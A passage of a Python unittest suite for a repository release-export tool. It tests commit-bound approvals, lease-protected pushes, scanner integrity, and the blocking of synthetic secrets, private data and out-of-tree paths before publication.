        self.assert_status(result, "INCOMPLETE", "github-unreadable")
        self.assertFalse((self.run / "approval.json").exists())
        self.assertFalse((self.home / ".local/state/coldlocker/release-approvals/fixture-user__calc").exists())

    def test_fork_contribution_approval_binds_the_commit_pushed(self):
        base = rc.git(self.repo, "rev-parse", "HEAD").decode().strip()
        (self.repo / "contribution.txt").write_text("A contribution.\n")
        self.testbed.commit("Add contribution")
        head = rc.git(self.repo, "rev-parse", "HEAD").decode().strip()

        rc.git(self.remote, "symbolic-ref", "HEAD", "refs/heads/main")
        with (self.fake_scanners(), patch.object(workflow, "scan_export", side_effect=self.passing_scan),
              patch.object(rc, "verify", side_effect=verified)):
            for run, ref in (("first", "refs/heads/main"), ("topic", "refs/heads/contribution")):
                self.assert_status(self.cli("plan", "--scanner", "gitleaks", run=run), "PASS")
                directory = workflow.run_directory(self.repo, run)
                flags = self.target_flags(ref=ref)
                if run == "topic":
                    rc.git(self.remote, "update-ref", "refs/heads/main", base)
                    allowlist = directory / "public-export.txt"
                    full_allowlist = allowlist.read_text()
                    allowlist.write_text(full_allowlist.replace("contribution.txt\n", ""))
                    self.assert_status(self.cli("export", "--verify", "--upstream-base", base, run=run), "PASS")
                    self.assert_status(self.cli("approve", *flags, run=run), "INCOMPLETE", "contribution-tree-mismatch")
                    allowlist.write_text(full_allowlist)
                exported = self.assert_status(self.cli("export", "--verify", "--upstream-base", base, run=run), "PASS")
                receipt = workflow.read_json(directory / "attempts" / exported["attempt"] / "receipt.json")
                if run == "topic":
                    rc.git(self.remote, "update-ref", "refs/heads/extra", base)
                    self.assert_status(self.cli("approve", *flags, run=run), "FAIL", "published-extra-refs")
                    rc.git(self.remote, "update-ref", "-d", "refs/heads/extra")
                approved = self.assert_status(self.cli("approve", *flags, run=run), "PASS")
                self.assertEqual(approved["release_head"], head)
                self.assertIsNone(approved["expected_public_head"])
                approval = workflow.read_json(directory / "approval.json")
                self.assertEqual(approval["release_head"], receipt["source_head"])
                self.assertEqual(approval["receipt_sha256"], receipt["receipt_sha256"])
                self.assertEqual(receipt["upstream_base"], base)
                self.assertEqual(receipt["export_tree"], rc.git(self.repo, "rev-parse", "HEAD^{tree}").decode().strip())
                self.push(run=directory)
                self.assertEqual(self.remote_head(ref), head)
                if run == "topic":
                    shipped = self.assert_status(self.cli("ship", *flags, run=run), "PASS")
                    self.assertEqual(shipped["final_gate"]["outcome"], "PASS")
                    with patch.object(workflow, "anonymous_url", return_value=str(self.remote)):
                        confirmed = self.assert_status(self.cli("confirm-public", run=run), "PASS")
                    self.assertEqual(confirmed["published_head"], head)
                else:
                    self.assert_status(self.cli("publish", *flags, run=run), "PASS")
        self.assertEqual(self.remote_head(), base)
        self.assertEqual(rc.git(self.remote, "rev-parse", head + "^").decode().strip(), base)

    def latest_attempt(self, prefix):
        return max(self.run.joinpath("attempts").glob(prefix + "-*"), key=lambda path: path.stat().st_mtime_ns)

    def evidence(self, attempt):
        path = attempt / "verify-evidence.json"
        if not path.is_file():
            self.fail("the attempt has no verify-evidence.json")
        return workflow.read_json(path)

    def test_export_emits_functional_evidence_bound_to_the_export_commit(self):
        self.testbed.git("remote", "add", "origin", "https://github.com/example/project.git")
        self.assert_status(self.cli("plan"), "PASS")
        self.assert_status(self.cli("export", "--verify"), "PASS")
        attempt = self.latest_attempt("export")
        receipt = workflow.read_json(attempt / "receipt.json")
        evidence = self.evidence(attempt)
        self.assertEqual(evidence["repo"], {"name": "example/project", "commit": receipt["export_head"]})
        self.assertEqual(rc.git(attempt / "export", "rev-parse", receipt["export_head"] + "^{tree}").decode().strip(), receipt["export_tree"])
        self.assertEqual(evidence["outcome"], "pass")
        self.assertNotIn("failure", evidence)
        self.assertEqual([(s["step"], s["command"], s["status"]) for s in evidence["steps"]],
                         [("quickstart 1", "python -c 'print(1)'", "pass"),
                          ("tests 2", "python -m unittest discover -s tests -q", "pass")])
        self.assertEqual(evidence["procedure"]["commands"], [s["command"] for s in evidence["steps"]])
        self.assertEqual(evidence["artifacts"][0]["path"], "receipt.json")
        self.assertEqual(evidence["artifacts"][0]["sha256"], rc.sha256((attempt / "receipt.json").read_bytes()))

    def test_failed_check_evidence_never_claims_pass_and_leaves_the_safety_verdict_alone(self):
        self.testbed.git("remote", "add", "origin", "git@github.com:example/project.git")
        manifest = {**self.testbed.manifest, "checks": [{"role": "tests", "argv": ["python", "-c", "import sys;sys.exit(3)"]}]}
        (self.repo / "release-check.json").write_text(json.dumps(manifest))
        self.testbed.commit("Failing tests")
        self.assert_status(self.cli("plan"), "PASS")
        self.assert_status(self.cli("check", "--verify"), "FAIL")
        attempt = self.latest_attempt("check")
        evidence = self.evidence(attempt)
        self.assertEqual(evidence["outcome"], "fail")
        self.assertEqual(evidence["failure"], {"class": "product", "cause": "test_failure", "detail": "command-failed"})
        self.assertEqual(evidence["steps"][-1]["status"], "fail")
        self.assertEqual(evidence["steps"][-1]["failing_excerpt"], "exit 3")
        self.assertEqual(workflow.read_json(attempt / "receipt.json")["outcome"], "FAIL")

    def test_unverified_evidence_is_incomplete_and_unnamed_sources_write_none(self):
        self.assert_status(self.cli("plan"), "PASS")
        self.assert_status(self.cli("export", "--verify"), "PASS")
        self.assertFalse((self.latest_attempt("export") / "verify-evidence.json").exists())
        self.testbed.git("remote", "add", "origin", "https://github.com/example/project")
        with patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("export", "--verify"), "PASS")
        evidence = self.evidence(self.latest_attempt("export"))
        self.assertEqual((evidence["outcome"], evidence["steps"], evidence["failure"]["cause"]), ("incomplete", [], "empty_run"))

    def test_passing_commands_with_a_post_install_block_are_not_pass_evidence(self):
        self.testbed.git("remote", "add", "origin", "https://github.com/example/project.git")
        def not_installed(repo, report_dir, scanner, manifest, timeout, **kwargs):
            scanner.add("verification", "quality", "project-not-installed", "pyproject.toml")
            return {"status": "pass", "dependencies": {"blocked": 0},
                    "commands": [{"step": 1, "role": "quickstart", "exit_code": 0, "duration_ms": 1, "output_fingerprint": "0"}]}
        self.assert_status(self.cli("plan"), "PASS")
        with patch.object(rc, "verify", side_effect=not_installed):
            self.cli("check", "--verify")
        evidence = self.evidence(self.latest_attempt("check"))
        self.assertEqual(evidence["outcome"], "incomplete")
        self.assertEqual(evidence["failure"], {"class": "harness", "cause": "unknown", "detail": "project-not-installed"})

    def export_path_review(self, relative, **changes):
        return {"scope": "tree", "kind": "export-path-review", "path": relative,
                "source_sha256": rc.sha256((self.repo / relative).read_bytes()),
                "reason": "Reviewed this exact synthetic public instruction file.", **changes}

    def test_export_path_review_selects_only_the_exact_file_and_expires(self):
        (self.repo / "AGENTS.md").write_text("Public product instructions\n")
        (self.repo / "CLAUDE.md").write_text("Public product instructions\n")
        manifest = {**self.testbed.manifest, "approvals": [self.export_path_review("AGENTS.md")]}
        (self.repo / "release-check.json").write_text(json.dumps(manifest))
        self.testbed.commit("Review one public instruction file")
        self.assert_status(self.cli("plan"), "PASS")
        paths = (self.run / "public-export.txt").read_text().splitlines()
        self.assertIn("AGENTS.md", paths)
        self.assertNotIn("CLAUDE.md", paths)
        (self.run / "public-export.txt").write_text("\n".join(paths + ["CLAUDE.md"]) + "\n")
        self.assert_status(self.cli("check", "--verify"), "INCOMPLETE", "allowlist-path")
        (self.run / "public-export.txt").write_text("\n".join(paths) + "\n")
        checked = self.assert_status(self.cli("check", "--verify", real=True), "PASS")
        coverage = workflow.read_json(self.run / "attempts" / checked["attempt"] / "report.json")["coverage"]
        self.assertIn("CLAUDE.md", coverage["excluded_paths"]["allowlist"])
        self.assertNotIn("AGENTS.md", coverage["excluded_paths"]["allowlist"])
        (self.repo / "AGENTS.md").write_text("Changed instructions\n")
        self.assert_status(self.cli("export", "--verify"), "INCOMPLETE", "allowlist-path")

    def test_export_path_review_rejects_globs_wrong_digests_and_missing_reasons(self):
        (self.repo / "AGENTS.md").write_text("Public product instructions\n")
        self.testbed.commit("Add public instructions")
        self.run.mkdir(parents=True)
        paths = workflow.proposed_paths(self.repo, self.testbed.manifest) + ["AGENTS.md"]
        (self.run / "public-export.txt").write_text("\n".join(paths) + "\n")
        for changes in ({"path": "AGENTS*"}, {"source_sha256": "0" * 64},
                        {"reason": ""}, {"scope": "history"}, {"source_sha256": None}):
            with self.subTest(changes=changes):
                manifest = {**self.testbed.manifest,
                            "approvals": [self.export_path_review("AGENTS.md", **changes)]}
                (self.repo / "release-check.json").write_text(json.dumps(manifest))
                self.assert_status(self.cli("plan"), "INCOMPLETE", "allowlist-path")

    def test_export_path_triage_is_applied_before_plan_check_and_approve(self):
        (self.repo / "AGENTS.md").write_text("Public product instructions\n")
        self.testbed.commit("Add public instructions")
        self.run.mkdir(parents=True)
        review = self.export_path_review("AGENTS.md")
        (self.run / "triage.json").write_text(json.dumps([
            {**review, "file_sha256": review["source_sha256"]}]))
        attempt = self.export()
        self.assertEqual((attempt / "export/AGENTS.md").read_text(), "Public product instructions\n")
        self.prepare()
        self.assertIn("AGENTS.md", workflow.read_json(self.run / "approval.json")["allowlist"])

    def test_export_path_review_never_waives_privacy_or_secrets(self):
        for number, content in enumerate(("Hidden" + "Person", "ghp_" + "a" * 30)):
            with self.subTest(number=number):
                (self.repo / "AGENTS.md").write_text(content)
                manifest = {**self.testbed.manifest, "approvals": [self.export_path_review("AGENTS.md")]}
                (self.repo / "release-check.json").write_text(json.dumps(manifest))
                self.testbed.commit("Review synthetic sensitive bytes")
                run = "sensitive" + str(number)
                self.assert_status(self.cli("plan", run=run), "PASS")
                with patch.object(rc, "verify", side_effect=verified), redirect_stderr(io.StringIO()):
                    result = self.assert_status(self.cli("check", "--verify", run=run), "FAIL")
                attempt = workflow.run_directory(self.repo, run) / "attempts" / result["attempt"]
                report = workflow.read_json(attempt / "report.json")
                self.assertTrue(any(not f["reviewed"] and f["kind"] == ("denylist" if number == 0 else "github-token")
                                    for f in report["findings"]))

    def test_export_path_review_cannot_admit_untracked_excluded_or_symlink_files(self):
        for path in ("AGENTS.md", ".env"):
            (self.repo / path).write_text("Public testbed\n")
        manifest = {**self.testbed.manifest,
                    "approvals": [self.export_path_review(path) for path in ("AGENTS.md", ".env")]}
        (self.repo / "release-check.json").write_text(json.dumps(manifest))
        self.run.mkdir(parents=True)
        original = workflow.proposed_paths(self.repo, self.testbed.manifest)
        for path in ("AGENTS.md", ".env", "../outside"):
            (self.run / "public-export.txt").write_text("\n".join(original + [path]) + "\n")
            self.assert_status(self.cli("plan"), "INCOMPLETE", "allowlist-path")
        self.testbed.commit("Track public instructions")
        (self.run / "public-export.txt").write_text("\n".join(original + [".env"]) + "\n")
        self.assert_status(self.cli("plan"), "INCOMPLETE", "allowlist-path")
        (self.run / "public-export.txt").write_text("\n".join(original + ["AGENTS.md"]) + "\n")
        (self.repo / "AGENTS.md").unlink()
        (self.repo / "AGENTS.md").symlink_to(self.repo / "README.md")
        self.assert_status(self.cli("plan"), "INCOMPLETE", "allowlist-file")

    def test_export_path_review_rechecks_the_actual_staged_bytes(self):
        (self.repo / "AGENTS.md").write_text("Reviewed public instructions\n")
        manifest = {**self.testbed.manifest, "approvals": [self.export_path_review("AGENTS.md")]}
        (self.repo / "release-check.json").write_text(json.dumps(manifest))
        self.testbed.commit("Review public instructions")
        original_copy = rc.copy_tree
        def copy_then_change(repo, target, *args, **kwargs):
            original_copy(repo, target, *args, **kwargs)
            (target / "AGENTS.md").write_text("Unreviewed replacement\n")
        with patch.object(rc, "copy_tree", side_effect=copy_then_change):
            self.assert_status(self.cli("plan"), "INCOMPLETE", "allowlist-path")

    def test_export_path_review_rejects_git_normalized_committed_bytes(self):
        (self.repo / ".gitattributes").write_text("AGENTS.md text\n")
        (self.repo / "AGENTS.md").write_bytes(b"Public instructions\r\n")
        manifest = {**self.testbed.manifest, "approvals": [self.export_path_review("AGENTS.md")]}
        (self.repo / "release-check.json").write_text(json.dumps(manifest))
        self.testbed.commit("Review source before Git normalization")
        self.assertEqual(rc.git(self.repo, "show", "HEAD:AGENTS.md"), b"Public instructions\n")
        self.assert_status(self.cli("plan"), "PASS")
        self.assert_status(self.cli("export", "--verify"), "INCOMPLETE", "allowlist-path")

    def test_approved_scanner_selection_cannot_be_removed_from_mutable_plan(self):
        attempt = self.export(("gitleaks",))
        self.prepare()
        self.push()
        (self.run / "plan.json").write_text('{"scanners":[]}')
        (attempt / "scanners.json").write_text('[]')
        self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE", "coverage-required")
        self.assertFalse((self.run / "published.json").exists())

    def test_scanner_digest_and_head_must_match_the_approval(self):
        attempt = self.export(("gitleaks",))
        scanners = next(c for c in workflow.read_json(attempt / "report.json")["coverage"]["categories"]
                        if c["category"] == "external scanners")
        self.assertEqual(scanners["status"], "see scanner results")
        self.assertIn("gitleaks", scanners["detail"])
        self.prepare()
        self.push()
        results = workflow.read_json(attempt / "scanners.json")
        results[0]["output_sha256"] = "b" * 64
        (attempt / "scanners.json").write_text(json.dumps(results))
        self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE", "approval-scanners")
        results[0]["export_head"] = "a" * 40
        (attempt / "scanners.json").write_text(json.dumps(results))
        self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE", "scanner-not-pass")
        self.assertFalse((self.run / "published.json").exists())

    def publish_with_listing(self, listing_text):
        self.export()
        self.prepare()
        self.push()
        listing = self.root / "listing.txt"
        if listing_text is not None:
            listing.write_text(listing_text)
        errors = io.StringIO()
        with redirect_stderr(errors):
            value = self.assert_status(self.cli("publish", *self.target_flags(), "--listing-source", str(listing)), "PASS")
        return value, errors.getvalue()

    def test_publish_reminds_when_the_repository_is_not_listed(self):
        value, errors = self.publish_with_listing("other-tool\npublic-tool\n")
        self.assertIn("Published public, but it is not in the listing source", value["reminder"])
        self.assertIn(value["reminder"], errors)

    def test_publish_is_silent_when_the_repository_is_listed(self):
        value, errors = self.publish_with_listing("other-tool\n{'slug': 'Public'}\n")
        self.assertNotIn("reminder", value)
        self.assertNotIn("listing", errors)

    def test_publish_reminds_when_the_listing_source_cannot_be_read(self):
        value, errors = self.publish_with_listing(None)
        self.assertIn("listing source could not be read", value["reminder"])
        self.assertIn(value["reminder"], errors)

    def test_target_ref_and_new_ref_lease(self):
        attempt = self.export()
        self.prepare()
        self.push()
        other = self.root / "other.git"
        subprocess.run(["git", "init", "-q", "--bare", str(other)], check=True, capture_output=True)
        self.assert_status(self.cli("publish", *self.target_flags(other)), "INCOMPLETE", "approval-target")
        self.assert_status(self.cli("publish", *self.target_flags(ref="refs/heads/other")), "INCOMPLETE", "approval-ref")
        rc.git(self.repo, "push", "--force", str(self.remote), "HEAD:refs/heads/main")
        old = self.remote_head()
        self.assert_status(self.cli("publish", *self.target_flags()), "FAIL", "target-moved")
        self.assertEqual(self.remote_head(), old)
        self.assertNotEqual(old, workflow.read_json(attempt / "receipt.json")["export_head"])

    def test_other_target_refs_block_approval(self):
        self.export()
        for ref in ("refs/heads/ci/coldbox", "refs/heads/release-v0.1.1", "refs/tags/v0.1.1"):
            rc.git(self.repo, "push", str(self.remote), "HEAD:" + ref)
        result = self.assert_status(self.cli("approve", *self.target_flags()), "FAIL", "published-extra-refs")
        self.assertNotIn("push", result)
        self.assertFalse((self.run / "approval.json").exists())
        self.assertEqual(self.remote_head(), "")

    def test_a_detached_target_head_blocks_approval(self):
        private = fixtures.private_root_commit(self.remote)
        rc.git(self.remote, "update-ref", "--no-deref", "HEAD", private)
        self.export()
        result = self.assert_status(self.cli("approve", *self.target_flags()), "FAIL", "published-extra-refs")
        self.assertNotIn("push", result)
        self.assertFalse((self.run / "approval.json").exists())
        self.assertEqual(self.remote_head(), "")
        self.assertEqual(rc.git(self.repo, "ls-remote", str(self.remote), "HEAD").decode().split("\t")[0], private)

    def public_history(self, *messages):
        work = self.root / "public-work"
        if not work.exists():
            rc.git(self.root, "clone", "-q", str(self.remote), str(work))
        for message in messages:
            (work / "README.md").write_text(message + "\n")
            rc.git(work, "add", "README.md")
            rc.git(work, "-c", "user.name=Release Export", "-c", "user.email=release-export", "-c", "commit.gpgsign=false",
                   "commit", "-q", "-m", message)
        rc.git(work, "push", "-q", str(self.remote), "HEAD:refs/heads/main")
        return self.remote_head()

    def published(self):
        return workflow.read_json(self.run / "published.json")

    def remote_git(self, *args):
        return rc.git(self.repo, "--git-dir=" + str(self.remote), *args).decode().split()

    def test_publish_appends_the_export_tree_on_the_signed_public_head(self):
        old = self.public_history("Earlier public release")
        attempt = self.export()
        receipt = workflow.read_json(attempt / "receipt.json")
        self.prepare()
        self.push()
        value = self.assert_status(self.cli("publish", *self.target_flags()), "PASS")
        head = self.remote_head()
        self.assertEqual(value["published_head"], head)
        self.assertNotEqual(head, receipt["export_head"])
        self.assertEqual(self.remote_git("rev-list", "--parents", "-n", "1", head), [head, old])
        self.assertEqual(self.remote_git("rev-parse", head + "^{tree}"), [receipt["export_tree"]])
        self.assertEqual(self.published(), {"export_head": receipt["export_head"], "receipt_sha256": receipt["receipt_sha256"],
                                            "parent": old, "published_head": head})

    def test_appended_release_reaches_only_public_history(self):
        old = self.public_history("First public release", "Second public release")
        self.export()
        self.prepare()
        self.push()
        self.assert_status(self.cli("publish", *self.target_flags()), "PASS")
        public = self.remote_git("rev-list", "--all")
        self.assertEqual(public[1:], rc.git(self.root / "public-work", "rev-list", old).decode().split())
        private = self.testbed.git("rev-list", "--all").decode().split()
        self.assertTrue(private)
        self.assertFalse(set(private) & set(public))
        for commit in private:
            with self.assertRaises(rc.AuditError):
                rc.git(self.repo, "--git-dir=" + str(self.remote), "cat-file", "-e", commit)

    def test_first_publication_is_a_parentless_lease_push_and_publish_never_pushes(self):
        attempt = self.export()
        self.prepare()
        record = workflow.read_json(self.run / "approval.json")
        command = workflow.push_command(self.run, record)
        self.assertEqual(command[3:], ["push", "--force-with-lease=refs/heads/main:", "public",
                                       record["release_head"] + ":refs/heads/main"])
        self.push()
        original = rc.git
        pushes = []
        def git(repo, *args, **kwargs):
            if "push" in args:
                pushes.append(args)
            return original(repo, *args, **kwargs)
        with patch.object(rc, "git", side_effect=git):
            self.assert_status(self.cli("publish", *self.target_flags()), "PASS")
        self.assertEqual(pushes, [])
        head = workflow.read_json(attempt / "receipt.json")["export_head"]
        self.assertEqual(self.remote_head(), head)
        self.assertEqual(self.remote_git("rev-list", "--parents", head), [head])
        self.assertEqual(self.published().get("parent", "missing"), None)

    def test_approve_prints_branch_push_before_create_only_tag_push(self):
        parent = self.public_history("Earlier public release")
        self.export()
        stderr = io.StringIO()
        with redirect_stderr(stderr):
            result = self.assert_status(self.cli("approve", *self.target_flags(),
                                                 "--refresh-from", parent, "--release-tag", "v0.4.0"), "PASS")
        release = shlex.quote(str(self.run / "release.git"))
        head = result["release_head"]
        lines = stderr.getvalue().splitlines()
        branch = f"Next: git -C {release} push --force-with-lease=refs/heads/main:{parent} public {head}:refs/heads/main"
        tag = f"git -C {release} push --force-with-lease=refs/tags/v0.4.0: public {head}:refs/tags/v0.4.0"
        self.assertEqual(lines[lines.index(branch) + 1], tag)

    def test_approve_prints_only_branch_push_without_release_tag(self):
        self.export()
        stderr = io.StringIO()
        with redirect_stderr(stderr):
            result = self.prepare()
        release = shlex.quote(str(self.run / "release.git"))
        head = result["release_head"]
        lines = [line for line in stderr.getvalue().splitlines() if " push " in line]
        self.assertEqual(lines, [
            f"Next: git -C {release} push --force-with-lease=refs/heads/main: public {head}:refs/heads/main",
        ])

    def test_a_public_head_that_moved_after_approval_stops_the_push_and_publish(self):
        self.public_history("Earlier public release")
        self.export()
        self.prepare()
        moved = self.public_history("Another public release")
        self.assertNotEqual(self.push(check=False).returncode, 0)
        self.assertEqual(self.remote_head(), moved)
        self.assert_status(self.cli("publish", *self.target_flags()), "FAIL", "target-moved")
        self.assertFalse((self.run / "published.json").exists())


    def test_publish_records_a_first_publication_and_runs_once(self):
        receipt = workflow.read_json(self.export() / "receipt.json")
        self.prepare()
        self.push()
        value = self.assert_status(self.cli("publish", *self.target_flags()), "PASS")
        self.assertEqual(value["published_head"], receipt["export_head"])
        self.assertEqual(self.published(), {"export_head": receipt["export_head"], "receipt_sha256": receipt["receipt_sha256"],
                                            "parent": None, "published_head": receipt["export_head"]})
        self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE", "already-published")

    def test_append_push_is_a_fast_forward_whose_only_parent_is_the_expected_head(self):
        old = self.public_history("Earlier public release")
        receipt = workflow.read_json(self.export() / "receipt.json")
        self.prepare()
        record = workflow.read_json(self.run / "approval.json")
        self.assertEqual(record["expected_public_head"], old)
        self.assertEqual(workflow.push_command(self.run, record)[4], "--force-with-lease=refs/heads/main:" + old)
        self.push()
        landed = self.remote_head()
        self.assertEqual(landed, record["release_head"])
        self.assertEqual(self.remote_git("rev-list", "--parents", "-n", "1", landed), [landed, old])
        self.assertEqual(self.remote_git("rev-parse", landed + "^{tree}"), [receipt["export_tree"]])
        self.assert_status(self.cli("publish", *self.target_flags()), "PASS")
        self.assertEqual(self.published(), {"export_head": receipt["export_head"], "receipt_sha256": receipt["receipt_sha256"],
                                            "parent": old, "published_head": landed})

    def test_interrupted_marker_writes_leave_no_partial_marker(self):
        receipt = workflow.read_json(self.export() / "receipt.json")
        original = rc.canonical_json
        def disk_full_on(key):
            def canonical_json(value):
                if isinstance(value, dict) and key in value:
                    raise OSError(28, "No space left on device")
                return original(value)
            return patch.object(rc, "canonical_json", side_effect=canonical_json)
        with disk_full_on("expected_public_head"):
            self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "workflow-incomplete")
        self.assertFalse((self.run / "approval.json").exists())
        self.prepare()
        self.push()
        def fsync(fd):
            if Path(os.readlink("/proc/self/fd/%d" % fd)).name.startswith(".published.json."):
                raise OSError(28, "No space left on device")
            return original_fsync(fd)
        original_fsync = os.fsync
        with patch.object(workflow.os, "fsync", side_effect=fsync):
            self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE", "workflow-incomplete")
        self.assertFalse((self.run / "published.json").exists())
        self.assertEqual(self.remote_head(), receipt["export_head"])
        self.assert_status(self.cli("publish", *self.target_flags()), "PASS")
        self.assertEqual(self.published()["published_head"], receipt["export_head"])
        self.assertEqual([p.name for p in self.run.iterdir() if p.name.startswith(".")], [])

    def test_publish_never_passes_when_the_public_head_cannot_be_read(self):
        self.public_history("Earlier public release")
        self.export()
        self.prepare()
        self.push()
        original = rc.git
        def git(repo, *args, **kwargs):
            if "ls-remote" in args:
                raise rc.AuditError("git-read-failed")
            return original(repo, *args, **kwargs)
        with patch.object(rc, "git", side_effect=git):
            self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE", "git-read-failed")
        hidden = self.root / "public-offline.git"
        self.remote.rename(hidden)
        self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE", "git-read-failed")
        hidden.rename(self.remote)
        self.assertFalse((self.run / "published.json").exists())

    def test_remote_race_before_the_first_push_is_stopped_by_the_lease(self):
        self.export()
        self.prepare()
        rc.git(self.repo, "push", str(self.remote), "HEAD:refs/heads/main")
        raced = self.remote_head()
        self.assertNotEqual(self.push(check=False).returncode, 0)
        self.assertEqual(self.remote_head(), raced)
        self.assert_status(self.cli("publish", *self.target_flags()), "FAIL", "target-moved")

    def test_signer_flags_are_gone(self):
        self.export()
        for flags in (["--identity", "owner"], ["--allowed-signers", str(self.root / "signers")],
                      ["--key", str(self.root / "key")], ["--scanner-waiver"]):
            with self.subTest(flags=flags), redirect_stderr(io.StringIO()), self.assertRaises(SystemExit):
                self.cli("approve", *self.target_flags(), *flags)
        self.assertFalse((self.run / "approval.json").exists())

    def test_policy_changes_and_unverified_exports_cannot_be_approved(self):
        self.export()
        self.assert_status(self.cli("approve", *[f for f in self.target_flags() if f != "--verify"]), "INCOMPLETE", "receipt-stale")
        self.assert_status(self.cli("approve", *self.target_flags(), "--timeout", "301"), "INCOMPLETE", "receipt-stale")
        self.testbed.denylist.write_bytes(self.testbed.denylist.read_bytes() + b"\n")
        self.reference.write_text(rc.sha256(self.testbed.denylist.read_bytes()) + "\n")
        self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "receipt-stale")

    def test_byte_bound_triage_carries_across_runs_and_expires_on_change(self):
        text = ('Public contact: help' + '@example.org\n')
        (self.repo / "contact.txt").write_text(text)
        self.testbed.commit("Add documented synthetic contact")
        self.assert_status(self.cli("plan"), "PASS")
        with patch.object(rc, "verify", side_effect=verified):
            first = self.assert_status(self.cli("check", "--verify"), "FAIL")
            report = workflow.read_json(self.run / "attempts" / first["attempt"] / "report.json")
            triage = [{**{k: f[k] for k in ("scope", "kind", "path", "fingerprint")},
                       "file_sha256": rc.sha256(text.encode())} for f in report["findings"] if f["kind"] == "email"]
            (self.run / "triage.json").write_text(json.dumps(triage))
            self.assert_status(self.cli("check", "--verify"), "PASS")
            self.assert_status(self.cli("plan", run="second"), "PASS")
            second = self.run.parent / "second"
            self.assertEqual(workflow.read_json(second / "triage.json"), triage)
            self.assert_status(self.cli("check", "--verify", run="second"), "PASS")
            (self.repo / "contact.txt").write_text(text + "Changed bytes\n")
            self.testbed.commit("Change documented contact")
            self.assert_status(self.cli("check", "--verify", run="second"), "FAIL")

    def review(self, answers):
        output, errors = io.StringIO(), io.StringIO()
        with patch.object(sys, "stdin", io.StringIO(answers)), redirect_stdout(output), redirect_stderr(errors):
            code = rc.main(["review", str(self.repo), "--run", "first"])
        return code, json.loads(output.getvalue()), errors.getvalue()

    def test_review_records_approve_exclude_and_fix_decisions_for_the_next_check(self):
        addresses = {name: name.split(".")[0] + "@example.org" for name in ("contact.txt", "extra.txt", "draft.txt")}
        for name, address in addresses.items():
            (self.repo / name).write_text("Contact: " + address + "\n" + ("Again: " + address + "\n" if name == "contact.txt" else ""))
        self.testbed.commit("Add synthetic contacts")
        self.assert_status(self.cli("plan"), "PASS")
        with patch.object(rc, "verify", side_effect=verified):
            first = self.assert_status(self.cli("check", "--verify"), "FAIL")
        report = workflow.read_json(self.run / "attempts" / first["attempt"] / "report.json")
        unresolved = sorted((f for f in report["findings"] if not f["reviewed"]),
                            key=lambda f: (f["path"], f["line"], f["scope"], f["kind"]))
        self.assertEqual({f["path"] for f in unresolved}, set(addresses))
        replies = {"contact.txt": "a\nVerified public support address.\n", "extra.txt": "e\n", "draft.txt": "x\nf\n"}
        earlier = next(f for f in unresolved if f["path"] == "extra.txt")
        (self.run / "triage.json").write_text(json.dumps([{"decision": "fix", "line": earlier["line"], **{
            k: earlier[k] for k in ("scope", "kind", "path", "fingerprint")}}]))
        answers, seen = "", set()
        for finding in unresolved:
            key = "extra.txt" if finding["path"] == "extra.txt" else tuple(finding[k] for k in ("scope", "kind", "path", "fingerprint"))
            if key not in seen:
                seen.add(key)
                answers += replies[finding["path"]]
        self.assertLess(len(seen), len(unresolved))
        code, value, errors = self.review(answers)
        self.assert_status((code, value), "PASS")
        for finding in unresolved:
            self.assertIn(f"{finding['path']}:{finding['line']} {finding['kind']}", errors)
        for address in addresses.values():
            self.assertNotIn(address, errors + json.dumps(value))
        triage = workflow.read_json(self.run / "triage.json")
        self.assertEqual({(item["decision"], item["path"]) for item in triage},
                         {("approve", "contact.txt"), ("exclude", "extra.txt"), ("fix", "draft.txt")})
        self.assertTrue(all(item["file_sha256"] == rc.sha256((self.repo / "contact.txt").read_bytes())
                            and item["reason"] == "Verified public support address."
                            for item in triage if item["decision"] == "approve"))
        self.assertNotIn("extra.txt", workflow.paths_for(self.repo, self.run, self.testbed.manifest))
        with patch.object(rc, "verify", side_effect=verified):
            second = self.assert_status(self.cli("check", "--verify"), "FAIL")
        report = workflow.read_json(self.run / "attempts" / second["attempt"] / "report.json")
        self.assertEqual({f["path"] for f in report["findings"] if not f["reviewed"]}, {"draft.txt"})
        self.assertTrue(any(f["reviewed"] and f["path"] == "contact.txt" for f in report["findings"]))
        self.assertFalse(any(f["path"] == "extra.txt" for f in report["findings"]))
        code, value, errors = self.review("f\n" * len(unresolved))
        self.assert_status((code, value), "PASS")
        self.assertEqual(value["pending"], 0)
        self.assertIn("draft.txt:1 email (recorded: fix, still unresolved)", errors)
        self.assertNotIn("extra.txt", errors)
        self.assertEqual(len(workflow.read_json(self.run / "triage.json")), len(triage))
        (self.run / "triage.json").write_text(json.dumps([*triage, {"decision": "ignore", "path": "draft.txt"}]))
        self.assert_status(self.review("")[:2], "INCOMPLETE", "triage-schema")
        (self.run / "triage.json").write_text(json.dumps(triage))
        (self.repo / "draft.txt").write_text("Contact: see the README\n")
        self.testbed.commit("Fix the draft contact")
        with patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("check", "--verify"), "PASS")
        self.assert_status(self.cli("plan", run="second"), "PASS")
        self.assertNotIn("extra.txt", (self.run.parent / "second" / "public-export.txt").read_text().splitlines())

    def test_plan_applies_inherited_exclusions_to_an_existing_allowlist(self):
        package = {"name": "testbed", "version": "1.0.0", "license": "MIT", "dependencies": {"example": "^1.0.0"}}
        lock = {"lockfileVersion": 3, "name": "testbed", "version": "1.0.0", "packages": {
            "": package, "node_modules/example": {"version": "1.0.0", "license": "MIT",
                "resolved": "https://registry.npmjs.org/example/-/example-1.0.0.tgz",
                "integrity": "sha512-" + "A" * 86 + "=="}}}
        (self.repo / "package.json").write_text(json.dumps(package))
        (self.repo / "package-lock.json").write_text(json.dumps(lock))
        self.testbed.commit("Add source dependency declarations")
        self.assert_status(self.cli("preflight"), "FAIL")
        listed = workflow.proposed_paths(self.repo, self.testbed.manifest)
        self.assertIn("package.json", listed)
        exclusions = [{"decision": "exclude", "path": name} for name in ("package.json", "package-lock.json")]
        self.run.mkdir(parents=True, exist_ok=True)
        (self.run / "public-export.txt").write_text("".join(p + "\n" for p in listed))
